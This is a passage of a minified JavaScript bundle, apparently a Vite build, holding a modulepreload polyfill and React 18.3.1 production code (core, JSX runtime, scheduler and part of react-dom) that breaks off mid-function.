(function() {
  const t = document.createElement("link").relList;
  if (t && t.supports && t.supports("modulepreload"))
      return;
  for (const l of document.querySelectorAll('link[rel="modulepreload"]'))
      r(l);
  new MutationObserver(l => {
      for (const i of l)
          if (i.type === "childList")
              for (const o of i.addedNodes)
                  o.tagName === "LINK" && o.rel === "modulepreload" && r(o)
  }
  ).observe(document, {
      childList: !0,
      subtree: !0
  });
  function n(l) {
      const i = {};
      return l.integrity && (i.integrity = l.integrity),
      l.referrerPolicy && (i.referrerPolicy = l.referrerPolicy),
      l.crossOrigin === "use-credentials" ? i.credentials = "include" : l.crossOrigin === "anonymous" ? i.credentials = "omit" : i.credentials = "same-origin",
      i
  }
  function r(l) {
      if (l.ep)
          return;
      l.ep = !0;
      const i = n(l);
      fetch(l.href, i)
  }
}
)();
var ls = {
  exports: {}
}
, ul = {}
, is = {
  exports: {}
}
, z = {};
/**
* @license React
* react.production.min.js
*
* Copyright (c) Facebook, Inc. and its affiliates.
*
* This source code is licensed under the MIT license found in the
* LICENSE file in the root directory of this source tree.
*/
var bn = Symbol.for("react.element")
, Cc = Symbol.for("react.portal")
, jc = Symbol.for("react.fragment")
, _c = Symbol.for("react.strict_mode")
, Pc = Symbol.for("react.profiler")
, Lc = Symbol.for("react.provider")
, Tc = Symbol.for("react.context")
, zc = Symbol.for("react.forward_ref")
, Ic = Symbol.for("react.suspense")
, Rc = Symbol.for("react.memo")
, Oc = Symbol.for("react.lazy")
, Xo = Symbol.iterator;
function Mc(e) {
  return e === null || typeof e != "object" ? null : (e = Xo && e[Xo] || e["@@iterator"],
  typeof e == "function" ? e : null)
}
var os = {
  isMounted: function() {
      return !1
  },
  enqueueForceUpdate: function() {},
  enqueueReplaceState: function() {},
  enqueueSetState: function() {}
}
, us = Object.assign
, ss = {};
function fn(e, t, n) {
  this.props = e,
  this.context = t,
  this.refs = ss,
  this.updater = n || os
}
fn.prototype.isReactComponent = {};
fn.prototype.setState = function(e, t) {
  if (typeof e != "object" && typeof e != "function" && e != null)
      throw Error("setState(...): takes an object of state variables to update or a function which returns an object of state variables.");
  this.updater.enqueueSetState(this, e, t, "setState")
}
;
fn.prototype.forceUpdate = function(e) {
  this.updater.enqueueForceUpdate(this, e, "forceUpdate")
}
;
function as() {}
as.prototype = fn.prototype;
function Gi(e, t, n) {
  this.props = e,
  this.context = t,
  this.refs = ss,
  this.updater = n || os
}
var Zi = Gi.prototype = new as;
Zi.constructor = Gi;
us(Zi, fn.prototype);
Zi.isPureReactComponent = !0;
var Yo = Array.isArray
, cs = Object.prototype.hasOwnProperty
, qi = {
  current: null
}
, ds = {
  key: !0,
  ref: !0,
  __self: !0,
  __source: !0
};
function fs(e, t, n) {
  var r, l = {}, i = null, o = null;
  if (t != null)
      for (r in t.ref !== void 0 && (o = t.ref),
      t.key !== void 0 && (i = "" + t.key),
      t)
          cs.call(t, r) && !ds.hasOwnProperty(r) && (l[r] = t[r]);
  var u = arguments.length - 2;
  if (u === 1)
      l.children = n;
  else if (1 < u) {
      for (var s = Array(u), d = 0; d < u; d++)
          s[d] = arguments[d + 2];
      l.children = s
  }
  if (e && e.defaultProps)
      for (r in u = e.defaultProps,
      u)
          l[r] === void 0 && (l[r] = u[r]);
  return {
      $$typeof: bn,
      type: e,
      key: i,
      ref: o,
      props: l,
      _owner: qi.current
  }
}
function Fc(e, t) {
  return {
      $$typeof: bn,
      type: e.type,
      key: t,
      ref: e.ref,
      props: e.props,
      _owner: e._owner
  }
}
function bi(e) {
  return typeof e == "object" && e !== null && e.$$typeof === bn
}
function Ac(e) {
  var t = {
      "=": "=0",
      ":": "=2"
  };
  return "$" + e.replace(/[=:]/g, function(n) {
      return t[n]
  })
}
var Jo = /\/+/g;
function Cl(e, t) {
  return typeof e == "object" && e !== null && e.key != null ? Ac("" + e.key) : t.toString(36)
}
function Cr(e, t, n, r, l) {
  var i = typeof e;
  (i === "undefined" || i === "boolean") && (e = null);
  var o = !1;
  if (e === null)
      o = !0;
  else
      switch (i) {
      case "string":
      case "number":
          o = !0;
          break;
      case "object":
          switch (e.$$typeof) {
          case bn:
          case Cc:
              o = !0
          }
      }
  if (o)
      return o = e,
      l = l(o),
      e = r === "" ? "." + Cl(o, 0) : r,
      Yo(l) ? (n = "",
      e != null && (n = e.replace(Jo, "$&/") + "/"),
      Cr(l, t, n, "", function(d) {
          return d
      })) : l != null && (bi(l) && (l = Fc(l, n + (!l.key || o && o.key === l.key ? "" : ("" + l.key).replace(Jo, "$&/") + "/") + e)),
      t.push(l)),
      1;
  if (o = 0,
  r = r === "" ? "." : r + ":",
  Yo(e))
      for (var u = 0; u < e.length; u++) {
          i = e[u];
          var s = r + Cl(i, u);
          o += Cr(i, t, n, s, l)
      }
  else if (s = Mc(e),
  typeof s == "function")
      for (e = s.call(e),
      u = 0; !(i = e.next()).done; )
          i = i.value,
          s = r + Cl(i, u++),
          o += Cr(i, t, n, s, l);
  else if (i === "object")
      throw t = String(e),
      Error("Objects are not valid as a React child (found: " + (t === "[object Object]" ? "object with keys {" + Object.keys(e).join(", ") + "}" : t) + "). If you meant to render a collection of children, use an array instead.");
  return o
}
function sr(e, t, n) {
  if (e == null)
      return e;
  var r = []
    , l = 0;
  return Cr(e, r, "", "", function(i) {
      return t.call(n, i, l++)
  }),
  r
}
function Dc(e) {
  if (e._status === -1) {
      var t = e._result;
      t = t(),
      t.then(function(n) {
          (e._status === 0 || e._status === -1) && (e._status = 1,
          e._result = n)
      }, function(n) {
          (e._status === 0 || e._status === -1) && (e._status = 2,
          e._result = n)
      }),
      e._status === -1 && (e._status = 0,
      e._result = t)
  }
  if (e._status === 1)
      return e._result.default;
  throw e._result
}
var de = {
  current: null
}
, jr = {
  transition: null
}
, Uc = {
  ReactCurrentDispatcher: de,
  ReactCurrentBatchConfig: jr,
  ReactCurrentOwner: qi
};
function ps() {
  throw Error("act(...) is not supported in production builds of React.")
}
z.Children = {
  map: sr,
  forEach: function(e, t, n) {
      sr(e, function() {
          t.apply(this, arguments)
      }, n)
  },
  count: function(e) {
      var t = 0;
      return sr(e, function() {
          t++
      }),
      t
  },
  toArray: function(e) {
      return sr(e, function(t) {
          return t
      }) || []
  },
  only: function(e) {
      if (!bi(e))
          throw Error("React.Children.only expected to receive a single React element child.");
      return e
  }
};
z.Component = fn;
z.Fragment = jc;
z.Profiler = Pc;
z.PureComponent = Gi;
z.StrictMode = _c;
z.Suspense = Ic;
z.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED = Uc;
z.act = ps;
z.cloneElement = function(e, t, n) {
  if (e == null)
      throw Error("React.cloneElement(...): The argument must be a React element, but you passed " + e + ".");
  var r = us({}, e.props)
    , l = e.key
    , i = e.ref
    , o = e._owner;
  if (t != null) {
      if (t.ref !== void 0 && (i = t.ref,
      o = qi.current),
      t.key !== void 0 && (l = "" + t.key),
      e.type && e.type.defaultProps)
          var u = e.type.defaultProps;
      for (s in t)
          cs.call(t, s) && !ds.hasOwnProperty(s) && (r[s] = t[s] === void 0 && u !== void 0 ? u[s] : t[s])
  }
  var s = arguments.length - 2;
  if (s === 1)
      r.children = n;
  else if (1 < s) {
      u = Array(s);
      for (var d = 0; d < s; d++)
          u[d] = arguments[d + 2];
      r.children = u
  }
  return {
      $$typeof: bn,
      type: e.type,
      key: l,
      ref: i,
      props: r,
      _owner: o
  }
}
;
z.createContext = function(e) {
  return e = {
      $$typeof: Tc,
      _currentValue: e,
      _currentValue2: e,
      _threadCount: 0,
      Provider: null,
      Consumer: null,
      _defaultValue: null,
      _globalName: null
  },
  e.Provider = {
      $$typeof: Lc,
      _context: e
  },
  e.Consumer = e
}
;
z.createElement = fs;
z.createFactory = function(e) {
  var t = fs.bind(null, e);
  return t.type = e,
  t
}
;
z.createRef = function() {
  return {
      current: null
  }
}
;
z.forwardRef = function(e) {
  return {
      $$typeof: zc,
      render: e
  }
}
;
z.isValidElement = bi;
z.lazy = function(e) {
  return {
      $$typeof: Oc,
      _payload: {
          _status: -1,
          _result: e
      },
      _init: Dc
  }
}
;
z.memo = function(e, t) {
  return {
      $$typeof: Rc,
      type: e,
      compare: t === void 0 ? null : t
  }
}
;
z.startTransition = function(e) {
  var t = jr.transition;
  jr.transition = {};
  try {
      e()
  } finally {
      jr.transition = t
  }
}
;
z.unstable_act = ps;
z.useCallback = function(e, t) {
  return de.current.useCallback(e, t)
}
;
z.useContext = function(e) {
  return de.current.useContext(e)
}
;
z.useDebugValue = function() {}
;
z.useDeferredValue = function(e) {
  return de.current.useDeferredValue(e)
}
;
z.useEffect = function(e, t) {
  return de.current.useEffect(e, t)
}
;
z.useId = function() {
  return de.current.useId()
}
;
z.useImperativeHandle = function(e, t, n) {
  return de.current.useImperativeHandle(e, t, n)
}
;
z.useInsertionEffect = function(e, t) {
  return de.current.useInsertionEffect(e, t)
}
;
z.useLayoutEffect = function(e, t) {
  return de.current.useLayoutEffect(e, t)
}
;
z.useMemo = function(e, t) {
  return de.current.useMemo(e, t)
}
;
z.useReducer = function(e, t, n) {
  return de.current.useReducer(e, t, n)
}
;
z.useRef = function(e) {
  return de.current.useRef(e)
}
;
z.useState = function(e) {
  return de.current.useState(e)
}
;
z.useSyncExternalStore = function(e, t, n) {
  return de.current.useSyncExternalStore(e, t, n)
}
;
z.useTransition = function() {
  return de.current.useTransition()
}
;
z.version = "18.3.1";
is.exports = z;
var K = is.exports;
/**
* @license React
* react-jsx-runtime.production.min.js
*
* Copyright (c) Facebook, Inc. and its affiliates.
*
* This source code is licensed under the MIT license found in the
* LICENSE file in the root directory of this source tree.
*/
var $c = K
, Vc = Symbol.for("react.element")
, Hc = Symbol.for("react.fragment")
, Bc = Object.prototype.hasOwnProperty
, Wc = $c.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED.ReactCurrentOwner
, Qc = {
  key: !0,
  ref: !0,
  __self: !0,
  __source: !0
};
function ms(e, t, n) {
  var r, l = {}, i = null, o = null;
  n !== void 0 && (i = "" + n),
  t.key !== void 0 && (i = "" + t.key),
  t.ref !== void 0 && (o = t.ref);
  for (r in t)
      Bc.call(t, r) && !Qc.hasOwnProperty(r) && (l[r] = t[r]);
  if (e && e.defaultProps)
      for (r in t = e.defaultProps,
      t)
          l[r] === void 0 && (l[r] = t[r]);
  return {
      $$typeof: Vc,
      type: e,
      key: i,
      ref: o,
      props: l,
      _owner: Wc.current
  }
}
ul.Fragment = Hc;
ul.jsx = ms;
ul.jsxs = ms;
ls.exports = ul;
var a = ls.exports
, hs = {
  exports: {}
}
, Ee = {}
, vs = {
  exports: {}
}
, gs = {};
/**
* @license React
* scheduler.production.min.js
*
* Copyright (c) Facebook, Inc. and its affiliates.
*
* This source code is licensed under the MIT license found in the
* LICENSE file in the root directory of this source tree.
*/
(function(e) {
  function t(k, P) {
      var T = k.length;
      k.push(P);
      e: for (; 0 < T; ) {
          var W = T - 1 >>> 1
            , Z = k[W];
          if (0 < l(Z, P))
              k[W] = P,
              k[T] = Z,
              T = W;
          else
              break e
      }
  }
  function n(k) {
      return k.length === 0 ? null : k[0]
  }
  function r(k) {
      if (k.length === 0)
          return null;
      var P = k[0]
        , T = k.pop();
      if (T !== P) {
          k[0] = T;
          e: for (var W = 0, Z = k.length, or = Z >>> 1; W < or; ) {
              var kt = 2 * (W + 1) - 1
                , Nl = k[kt]
                , Et = kt + 1
                , ur = k[Et];
              if (0 > l(Nl, T))
                  Et < Z && 0 > l(ur, Nl) ? (k[W] = ur,
                  k[Et] = T,
                  W = Et) : (k[W] = Nl,
                  k[kt] = T,
                  W = kt);
              else if (Et < Z && 0 > l(ur, T))
                  k[W] = ur,
                  k[Et] = T,
                  W = Et;
              else
                  break e
          }
      }
      return P
  }
  function l(k, P) {
      var T = k.sortIndex - P.sortIndex;
      return T !== 0 ? T : k.id - P.id
  }
  if (typeof performance == "object" && typeof performance.now == "function") {
      var i = performance;
      e.unstable_now = function() {
          return i.now()
      }
  } else {
      var o = Date
        , u = o.now();
      e.unstable_now = function() {
          return o.now() - u
      }
  }
  var s = []
    , d = []
    , v = 1
    , h = null
    , m = 3
    , w = !1
    , x = !1
    , S = !1
    , R = typeof setTimeout == "function" ? setTimeout : null
    , f = typeof clearTimeout == "function" ? clearTimeout : null
    , c = typeof setImmediate < "u" ? setImmediate : null;
  typeof navigator < "u" && navigator.scheduling !== void 0 && navigator.scheduling.isInputPending !== void 0 && navigator.scheduling.isInputPending.bind(navigator.scheduling);
  function p(k) {
      for (var P = n(d); P !== null; ) {
          if (P.callback === null)
              r(d);
          else if (P.startTime <= k)
              r(d),
              P.sortIndex = P.expirationTime,
              t(s, P);
          else
              break;
          P = n(d)
      }
  }
  function g(k) {
      if (S = !1,
      p(k),
      !x)
          if (n(s) !== null)
              x = !0,
              se(E);
          else {
              var P = n(d);
              P !== null && Be(g, P.startTime - k)
          }
  }
  function E(k, P) {
      x = !1,
      S && (S = !1,
      f(_),
      _ = -1),
      w = !0;
      var T = m;
      try {
          for (p(P),
          h = n(s); h !== null && (!(h.expirationTime > P) || k && !pe()); ) {
              var W = h.callback;
              if (typeof W == "function") {
                  h.callback = null,
                  m = h.priorityLevel;
                  var Z = W(h.expirationTime <= P);
                  P = e.unstable_now(),
                  typeof Z == "function" ? h.callback = Z : h === n(s) && r(s),
                  p(P)
              } else
                  r(s);
              h = n(s)
          }
          if (h !== null)
              var or = !0;
          else {
              var kt = n(d);
              kt !== null && Be(g, kt.startTime - P),
              or = !1
          }
          return or
      } finally {
          h = null,
          m = T,
          w = !1
      }
  }
  var C = !1
    , j = null
    , _ = -1
    , U = 5
    , L = -1;
  function pe() {
      return !(e.unstable_now() - L < U)
  }
  function xt() {
      if (j !== null) {
          var k = e.unstable_now();
          L = k;
          var P = !0;
          try {
              P = j(!0, k)
          } finally {
              P ? St() : (C = !1,
              j = null)
          }
      } else
          C = !1
  }
  var St;
  if (typeof c == "function")
      St = function() {
          c(xt)
      }
      ;
  else if (typeof MessageChannel < "u") {
      var ir = new MessageChannel
        , Y = ir.port2;
      ir.port1.onmessage = xt,
      St = function() {
          Y.postMessage(null)
      }
  } else
      St = function() {
          R(xt, 0)
      }
      ;
  function se(k) {
      j = k,
      C || (C = !0,
      St())
  }
  function Be(k, P) {
      _ = R(function() {
          k(e.unstable_now())
      }, P)
  }
  e.unstable_IdlePriority = 5,
  e.unstable_ImmediatePriority = 1,
  e.unstable_LowPriority = 4,
  e.unstable_NormalPriority = 3,
  e.unstable_Profiling = null,
  e.unstable_UserBlockingPriority = 2,
  e.unstable_cancelCallback = function(k) {
      k.callback = null
  }
  ,
  e.unstable_continueExecution = function() {
      x || w || (x = !0,
      se(E))
  }
  ,
  e.unstable_forceFrameRate = function(k) {
      0 > k || 125 < k ? console.error("forceFrameRate takes a positive int between 0 and 125, forcing frame rates higher than 125 fps is not supported") : U = 0 < k ? Math.floor(1e3 / k) : 5
  }
  ,
  e.unstable_getCurrentPriorityLevel = function() {
      return m
  }
  ,
  e.unstable_getFirstCallbackNode = function() {
      return n(s)
  }
  ,
  e.unstable_next = function(k) {
      switch (m) {
      case 1:
      case 2:
      case 3:
          var P = 3;
          break;
      default:
          P = m
      }
      var T = m;
      m = P;
      try {
          return k()
      } finally {
          m = T
      }
  }
  ,
  e.unstable_pauseExecution = function() {}
  ,
  e.unstable_requestPaint = function() {}
  ,
  e.unstable_runWithPriority = function(k, P) {
      switch (k) {
      case 1:
      case 2:
      case 3:
      case 4:
      case 5:
          break;
      default:
          k = 3
      }
      var T = m;
      m = k;
      try {
          return P()
      } finally {
          m = T
      }
  }
  ,
  e.unstable_scheduleCallback = function(k, P, T) {
      var W = e.unstable_now();
      switch (typeof T == "object" && T !== null ? (T = T.delay,
      T = typeof T == "number" && 0 < T ? W + T : W) : T = W,
      k) {
      case 1:
          var Z = -1;
          break;
      case 2:
          Z = 250;
          break;
      case 5:
          Z = 1073741823;
          break;
      case 4:
          Z = 1e4;
          break;
      default:
          Z = 5e3
      }
      return Z = T + Z,
      k = {
          id: v++,
          callback: P,
          priorityLevel: k,
          startTime: T,
          expirationTime: Z,
          sortIndex: -1
      },
      T > W ? (k.sortIndex = T,
      t(d, k),
      n(s) === null && k === n(d) && (S ? (f(_),
      _ = -1) : S = !0,
      Be(g, T - W))) : (k.sortIndex = Z,
      t(s, k),
      x || w || (x = !0,
      se(E))),
      k
  }
  ,
  e.unstable_shouldYield = pe,
  e.unstable_wrapCallback = function(k) {
      var P = m;
      return function() {
          var T = m;
          m = P;
          try {
              return k.apply(this, arguments)
          } finally {
              m = T
          }
      }
  }
}
)(gs);
vs.exports = gs;
var Kc = vs.exports;
/**
* @license React
* react-dom.production.min.js
*
* Copyright (c) Facebook, Inc. and its affiliates.
*
* This source code is licensed under the MIT license found in the
* LICENSE file in the root directory of this source tree.
*/
var Xc = K
, ke = Kc;
function y(e) {
  for (var t = "https://reactjs.org/docs/error-decoder.html?invariant=" + e, n = 1; n < arguments.length; n++)
      t += "&args[]=" + encodeURIComponent(arguments[n]);
  return "Minified React error #" + e + "; visit " + t + " for the full message or use the non-minified dev environment for full errors and additional helpful warnings."
}
var ys = new Set
, Fn = {};
function Ft(e, t) {
  ln(e, t),
  ln(e + "Capture", t)
}
function ln(e, t) {
  for (Fn[e] = t,
  e = 0; e < t.length; e++)
      ys.add(t[e])
}
var Je = !(typeof window > "u" || typeof window.document > "u" || typeof window.document.createElement > "u")
, li = Object.prototype.hasOwnProperty
, Yc = /^[:A-Z_a-z\u00C0-\u00D6\u00D8-\u00F6\u00F8-\u02FF\u0370-\u037D\u037F-\u1FFF\u200C-\u200D\u2070-\u218F\u2C00-\u2FEF\u3001-\uD7FF\uF900-\uFDCF\uFDF0-\uFFFD][:A-Z_a-z\u00C0-\u00D6\u00D8-\u00F6\u00F8-\u02FF\u0370-\u037D\u037F-\u1FFF\u200C-\u200D\u2070-\u218F\u2C00-\u2FEF\u3001-\uD7FF\uF900-\uFDCF\uFDF0-\uFFFD\-.0-9\u00B7\u0300-\u036F\u203F-\u2040]*$/
, Go = {}
, Zo = {};
function Jc(e) {
  return li.call(Zo, e) ? !0 : li.call(Go, e) ? !1 : Yc.test(e) ? Zo[e] = !0 : (Go[e] = !0,
  !1)
}
function Gc(e, t, n, r) {
  if (n !== null && n.type === 0)
      return !1;
  switch (typeof t) {
  case "function":
  case "symbol":
      return !0;
  case "boolean":
      return r ? !1 : n !== null ? !n.acceptsBooleans : (e = e.toLowerCase().slice(0, 5),
      e !== "data-" && e !== "aria-");
  default:
      return !1
  }
}
function Zc(e, t, n, r) {
  if (t === null || typeof t > "u" || Gc(e, t, n, r))
      return !0;
  if (r)
      return !1;
  if (n !== null)
      switch (n.type) {
      case 3:
          return !t;
      case 4:
          return t === !1;
      case 5:
          return isNaN(t);
      case 6:
          return isNaN(t) || 1 > t
      }
  return !1
}
function fe(e, t, n, r, l, i, o) {
  this.acceptsBooleans = t === 2 || t === 3 || t === 4,
  this.attributeName = r,
  this.attributeNamespace = l,
  this.mustUseProperty = n,
  this.propertyName = e,
  this.type = t,
  this.sanitizeURL = i,
  this.removeEmptyString = o
}
var re = {};
"children dangerouslySetInnerHTML defaultValue defaultChecked innerHTML suppressContentEditableWarning suppressHydrationWarning style".split(" ").forEach(function(e) {
  re[e] = new fe(e,0,!1,e,null,!1,!1)
});
[["acceptCharset", "accept-charset"], ["className", "class"], ["htmlFor", "for"], ["httpEquiv", "http-equiv"]].forEach(function(e) {
  var t = e[0];
  re[t] = new fe(t,1,!1,e[1],null,!1,!1)
});
["contentEditable", "draggable", "spellCheck", "value"].forEach(function(e) {
  re[e] = new fe(e,2,!1,e.toLowerCase(),null,!1,!1)
});
["autoReverse", "externalResourcesRequired", "focusable", "preserveAlpha"].forEach(function(e) {
  re[e] = new fe(e,2,!1,e,null,!1,!1)
});
"allowFullScreen async autoFocus autoPlay controls default defer disabled disablePictureInPicture disableRemotePlayback formNoValidate hidden loop noModule noValidate open playsInline readOnly required reversed scoped seamless itemScope".split(" ").forEach(function(e) {
  re[e] = new fe(e,3,!1,e.toLowerCase(),null,!1,!1)
});
["checked", "multiple", "muted", "selected"].forEach(function(e) {
  re[e] = new fe(e,3,!0,e,null,!1,!1)
});
["capture", "download"].forEach(function(e) {
  re[e] = new fe(e,4,!1,e,null,!1,!1)
});
["cols", "rows", "size", "span"].forEach(function(e) {
  re[e] = new fe(e,6,!1,e,null,!1,!1)
});
["rowSpan", "start"].forEach(function(e) {
  re[e] = new fe(e,5,!1,e.toLowerCase(),null,!1,!1)
});
var eo = /[\-:]([a-z])/g;
function to(e) {
  return e[1].toUpperCase()
}
"accent-height alignment-baseline arabic-form baseline-shift cap-height clip-path clip-rule color-interpolation color-interpolation-filters color-profile color-rendering dominant-baseline enable-background fill-opacity fill-rule flood-color flood-opacity font-family font-size font-size-adjust font-stretch font-style font-variant font-weight glyph-name glyph-orientation-horizontal glyph-orientation-vertical horiz-adv-x horiz-origin-x image-rendering letter-spacing lighting-color marker-end marker-mid marker-start overline-position overline-thickness paint-order panose-1 pointer-events rendering-intent shape-rendering stop-color stop-opacity strikethrough-position strikethrough-thickness stroke-dasharray stroke-dashoffset stroke-linecap stroke-linejoin stroke-miterlimit stroke-opacity stroke-width text-anchor text-decoration text-rendering underline-position underline-thickness unicode-bidi unicode-range units-per-em v-alphabetic v-hanging v-ideographic v-mathematical vector-effect vert-adv-y vert-origin-x vert-origin-y word-spacing writing-mode xmlns:xlink x-height".split(" ").forEach(function(e) {
  var t = e.replace(eo, to);
  re[t] = new fe(t,1,!1,e,null,!1,!1)
});
"xlink:actuate xlink:arcrole xlink:role xlink:show xlink:title xlink:type".split(" ").forEach(function(e) {
  var t = e.replace(eo, to);
  re[t] = new fe(t,1,!1,e,"http://www.w3.org/1999/xlink",!1,!1)
});
["xml:base", "xml:lang", "xml:space"].forEach(function(e) {
  var t = e.replace(eo, to);
  re[t] = new fe(t,1,!1,e,"http://www.w3.org/XML/1998/namespace",!1,!1)
});
["tabIndex", "crossOrigin"].forEach(function(e) {
  re[e] = new fe(e,1,!1,e.toLowerCase(),null,!1,!1)
});
re.xlinkHref = new fe("xlinkHref",1,!1,"xlink:href","http://www.w3.org/1999/xlink",!0,!1);
["src", "href", "action", "formAction"].forEach(function(e) {
  re[e] = new fe(e,1,!1,e.toLowerCase(),null,!0,!0)
});
function no(e, t, n, r) {
  var l = re.hasOwnProperty(t) ? re[t] : null;
  (l !== null ? l.type !== 0 : r || !(2 < t.length) || t[0] !== "o" && t[0] !== "O" || t[1] !== "n" && t[1] !== "N") && (Zc(t, n, l, r) && (n = null),
  r || l === null ? Jc(t) && (n === null ? e.removeAttribute(t) : e.setAttribute(t, "" + n)) : l.mustUseProperty ? e[l.propertyName] = n === null ? l.type === 3 ? !1 : "" : n : (t = l.attributeName,
  r = l.attributeNamespace,
  n === null ? e.removeAttribute(t) : (l = l.type,
  n = l === 3 || l === 4 && n === !0 ? "" : "" + n,
  r ? e.setAttributeNS(r, t, n) : e.setAttribute(t, n))))
}
var be = Xc.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED
, ar = Symbol.for("react.element")
, $t = Symbol.for("react.portal")
, Vt = Symbol.for("react.fragment")
, ro = Symbol.for("react.strict_mode")
, ii = Symbol.for("react.profiler")
, ws = Symbol.for("react.provider")
, xs = Symbol.for("react.context")
, lo = Symbol.for("react.forward_ref")
, oi = Symbol.for("react.suspense")
, ui = Symbol.for("react.suspense_list")
, io = Symbol.for("react.memo")
, tt = Symbol.for("react.lazy")
, Ss = Symbol.for("react.offscreen")
, qo = Symbol.iterator;
function hn(e) {
  return e === null || typeof e != "object" ? null : (e = qo && e[qo] || e["@@iterator"],
  typeof e == "function" ? e : null)
}
var H = Object.assign, jl;
function En(e) {
  if (jl === void 0)
      try {
          throw Error()
      } catch (n) {
          var t = n.stack.trim().match(/\n( *(at )?)/);
          jl = t && t[1] || ""
      }
  return `
` + jl + e
}
var _l = !1;
function Pl(e, t) {
  if (!e || _l)
      return "";
  _l = !0;
  var n = Error.prepareStackTrace;
  Error.prepareStackTrace = void 0;
  try {
      if (t)
          if (t = function() {
              throw Error()
          }
          ,
          Object.defineProperty(t.prototype, "props", {
              set: function() {
                  throw Error()
              }
          }),
          typeof Reflect == "object" && Reflect.construct) {
              try {
                  Reflect.construct(t, [])
              } catch (d) {
                  var r = d
              }
              Reflect.construct(e, [], t)
          } else {
              try {
                  t.call()
              } catch (d) {
                  r = d
              }
              e.call(t.prototype)
          }
      else {
          try {
              throw Error()
          } catch (d) {
              r = d
          }
          e()
      }
  } catch (d) {
      if (d && r && typeof d.stack == "string") {
          for (var l = d.stack.split(`
`), i = r.stack.split(`
`), o = l.length - 1, u = i.length - 1; 1 <= o && 0 <= u && l[o] !== i[u]; )
              u--;
          for (; 1 <= o && 0 <= u; o--,
          u--)
              if (l[o] !== i[u]) {
                  if (o !== 1 || u !== 1)
                      do
                          if (o--,
                          u--,
                          0 > u || l[o] !== i[u]) {
                              var s = `
` + l[o].replace(" at new ", " at ");
                              return e.displayName && s.includes("<anonymous>") && (s = s.replace("<anonymous>", e.displayName)),
                              s
                          }
                      while (1 <= o && 0 <= u);
                  break
              }
      }
  } finally {
      _l = !1,
      Error.prepareStackTrace = n
  }
  return (e = e ? e.displayName || e.name : "") ? En(e) : ""
}
function qc(e) {
  switch (e.tag) {
  case 5:
      return En(e.type);
  case 16:
      return En("Lazy");
  case 13:
      return En("Suspense");
  case 19:
      return En("SuspenseList");
  case 0:
  case 2:
  case 15:
      return e = Pl(e.type, !1),
      e;
  case 11:
      return e = Pl(e.type.render, !1),
      e;
  case 1:
      return e = Pl(e.type, !0),
      e;
  default:
      return ""
  }
}
function si(e) {
  if (e == null)
      return null;
  if (typeof e == "function")
      return e.displayName || e.name || null;
  if (typeof e == "string")
      return e;
  switch (e) {
  case Vt:
      return "Fragment";
  case $t:
      return "Portal";
  case ii:
      return "Profiler";
  case ro:
      return "StrictMode";
  case oi:
      return "Suspense";
  case ui:
      return "SuspenseList"
  }
  if (typeof e == "object")
      switch (e.$$typeof) {
      case xs:
          return (e.displayName || "Context") + ".Consumer";
      case ws:
          return (e._context.displayName || "Context") + ".Provider";
      case lo:
          var t = e.render;
          return e = e.displayName,
          e || (e = t.displayName || t.name || "",
          e = e !== "" ? "ForwardRef(" + e + ")" : "ForwardRef"),
          e;
      case io:
          return t = e.displayName || null,
          t !== null ? t : si(e.type) || "Memo";
      case tt:
          t = e._payload,
          e = e._init;
          try {
              return si(e(t))
          } catch {}
      }
  return null
}
function bc(e) {
  var t = e.type;
  switch (e.tag) {
  case 24:
      return "Cache";
  case 9:
      return (t.displayName || "Context") + ".Consumer";
  case 10:
      return (t._context.displayName || "Context") + ".Provider";
  case 18:
      return "DehydratedFragment";
  case 11:
      return e = t.render,
      e = e.displayName || e.name || "",
      t.displayName || (e !== "" ? "ForwardRef(" + e + ")" : "ForwardRef");
  case 7:
      return "Fragment";
  case 5:
      return t;
  case 4:
      return "Portal";
  case 3:
      return "Root";
  case 6:
      return "Text";
  case 16:
      return si(t);
  case 8:
      return t === ro ? "StrictMode" : "Mode";
  case 22:
      return "Offscreen";
  case 12:
      return "Profiler";
  case 21:
      return "Scope";
  case 13:
      return "Suspense";
  case 19:
      return "SuspenseList";
  case 25:
      return "TracingMarker";
  case 1:
  case 0:
  case 17:
  case 2:
  case 14:
  case 15:
      if (typeof t == "function")
          return t.displayName || t.name || null;
      if (typeof t == "string")
          return t
  }
  return null
}
function ht(e) {
  switch (typeof e) {
  case "boolean":
  case "number":
  case "string":
  case "undefined":
      return e;
  case "object":
      return e;
  default:
      return ""
  }
}
function ks(e) {
  var t = e.type;
  return (e = e.nodeName) && e.toLowerCase() === "input" && (t === "checkbox" || t === "radio")
}
function ed(e) {
  var t = ks(e) ? "checked" : "value"
    , n = Object.getOwnPropertyDescriptor(e.constructor.prototype, t)
    , r = "" + e[t];
  if (!e.hasOwnProperty(t) && typeof n < "u" && typeof n.get == "function" && typeof n.set == "function") {
      var l = n.get
        , i = n.set;
      return Object.defineProperty(e, t, {
          configurable: !0,
          get: function() {
              return l.call(this)
          },
          set: function(o) {
              r = "" + o,
              i.call(this, o)
          }
      }),
      Object.defineProperty(e, t, {
          enumerable: n.enumerable
      }),
      {
          getValue: function() {
              return r
          },
          setValue: function(o) {
              r = "" + o
          },
          stopTracking: function() {
              e._valueTracker = null,
              delete e[t]
          }
      }
  }
}
function cr(e) {
  e._valueTracker || (e._valueTracker = ed(e))
}
function Es(e) {
  if (!e)
      return !1;
  var t = e._valueTracker;
  if (!t)
      return !0;
  var n = t.getValue()
    , r = "";
  return e && (r = ks(e) ? e.checked ? "true" : "false" : e.value),
  e = r,
  e !== n ? (t.setValue(e),
  !0) : !1
}
function Ar(e) {
  if (e = e || (typeof document < "u" ? document : void 0),
  typeof e > "u")
      return null;
  try {
      return e.activeElement || e.body
  } catch {
      return e.body
  }
}
function ai(e, t) {
  var n = t.checked;
  return H({}, t, {
      defaultChecked: void 0,
      defaultValue: void 0,
      value: void 0,
      checked: n ?? e._wrapperState.initialChecked
  })
}
function bo(e, t) {
  var n = t.defaultValue == null ? "" : t.defaultValue
    , r = t.checked != null ? t.checked : t.defaultChecked;
  n = ht(t.value != null ? t.value : n),
  e._wrapperState = {
      initialChecked: r,
      initialValue: n,
      controlled: t.type === "checkbox" || t.type === "radio" ? t.checked != null : t.value != null
  }
}
function Ns(e, t) {
  t = t.checked,
  t != null && no(e, "checked", t, !1)
}
function ci(e, t) {
  Ns(e, t);
  var n = ht(t.value)
    , r = t.type;
  if (n != null)
      r === "number" ? (n === 0 && e.value === "" || e.value != n) && (e.value = "" + n) : e.value !== "" + n && (e.value = "" + n);
